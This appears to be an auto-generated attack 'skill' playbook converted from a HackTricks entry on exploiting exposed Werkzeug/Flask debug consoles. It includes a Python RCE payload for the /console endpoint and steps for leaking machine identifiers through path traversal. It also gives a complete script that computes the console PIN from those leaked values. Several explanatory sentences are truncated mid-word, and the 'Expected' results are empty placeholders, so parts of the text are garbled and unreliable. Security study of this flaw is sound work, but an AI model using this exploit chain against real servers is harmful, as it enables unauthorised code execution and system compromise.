---
id: challenge-werkzeug-flask-debug-02ff4f
name: Werkzeug / Flask Debug
description: If debug is active you could try to access to /console and gain RCE. There is also several exploits on the internet like this or one in metasploit.
category: web
triggers: [werkzeug flask debug, path_traversal, unknown, werkzeug, flask, debug]
tools: [python, file, dig]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-6cdea55d9273
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Werkzeug / Flask Debug

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-6cdea55d9273.json` (`TECH-B9653BEFC48FFD7D`)
**Source validation:** `imported`

## When to use

- Werkzeug / Flask Debug
- path_traversal
- Unknown

## Steps

### 1. Console RCE

If debug is active you could try to access to /console and gain RCE. There is also several exploits on the internet like this or one in metasploit.

```python
__import__('os').popen('whoami').read();
```

### 2. Werkzeug Console PIN Exploit

Force a debug error page in the app to see this: A message regarding the "console locked" scenario is encountered when attempting to access Werkzeug's debug interface, indicating a requirement for a PIN to unlock the console. The suggestion is made to exploit the console PIN by analyzing the PIN generation algorithm in Werkzeug’s debug initialization file (init.py). The PIN generation mechanism can be studied from the Werkzeug source code repository, though it is advised to procure the actual se

**Expected:** The console is locked and needs to be unlocked by entering the PIN. You can find the PIN printed out on the standard output of your shell that runs the server

### 3. **`private_bits`**

uuid.getnode(): Fetches the MAC address of the current machine, with str(uuid.getnode()) translating it into a decimal format. To determine the server's MAC address, one must identify the active network interface used by the app (e.g., ens3). In cases of uncertainty, leak /proc/net/arp to find the device ID, then extract the MAC address from /sys/class/net//address. Conversion of a hexadecimal MAC address to decimal can be performed as shown below: Example MAC address: 56:00:02:7a:23:ac print(0x

```python
def get_machine_id() -> t.Optional[t.Union[str, bytes]]:
    global _machine_id

    if _machine_id is not None:
        return _machine_id

    def _generate() -> t.Optional[t.Union[str, bytes]]:
        linux = b""

        # machine-id is stable across boots, boot_id is not.
        for filename in "/etc/machine-id", "/proc/sys/kernel/random/boot_id":
            try:
                with open(filename, "rb") as f:
                    value = f.readline().strip()
            except OSError:
                continue

            if value:
                linux += value
                break

        # Containers share the same machine id, add some cgroup
        # information. This is used outside containers too but should be
        # relatively stable across boots.
        try:
            with open("/proc/self/cgroup", "rb") as f:
                linux += f.readline().strip().rpartition(b"/")[2]
        except OSError:
            pass

        if linux:
            return linux

        # On OS X, use ioreg to get the computer's serial number.
        try:
```

**Expected:** output.

### 4. **`private_bits`** (command 2)

uuid.getnode(): Fetches the MAC address of the current machine, with str(uuid.getnode()) translating it into a decimal format. To determine the server's MAC address, one must identify the active network interface used by the app (e.g., ens3). In cases of uncertainty, leak /proc/net/arp to find the device ID, then extract the MAC address from /sys/class/net//address. Conversion of a hexadecimal MAC address to decimal can be performed as shown below: Example MAC address: 56:00:02:7a:23:ac print(0x

```python
import hashlib
from itertools import chain
probably_public_bits = [
    'web3_user',  # username
    'flask.app',  # modname
    'Flask',  # getattr(app, '__name__', getattr(app.__class__, '__name__'))
    '/usr/local/lib/python3.5/dist-packages/flask/app.py'  # getattr(mod, '__file__', None),
]

private_bits = [
    '279275995014060',  # str(uuid.getnode()),  /sys/class/net/ens33/address
    'd4e6cb65d59544f3331ea0425dc555a1'  # get_machine_id(), /etc/machine-id
]

# h = hashlib.md5()  # Changed in https://werkzeug.palletsprojects.com/en/2.2.x/changes/#version-2-0-0
h = hashlib.sha1()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')
# h.update(b'shittysalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv = None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num

print(rv)
```

**Expected:** output.

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
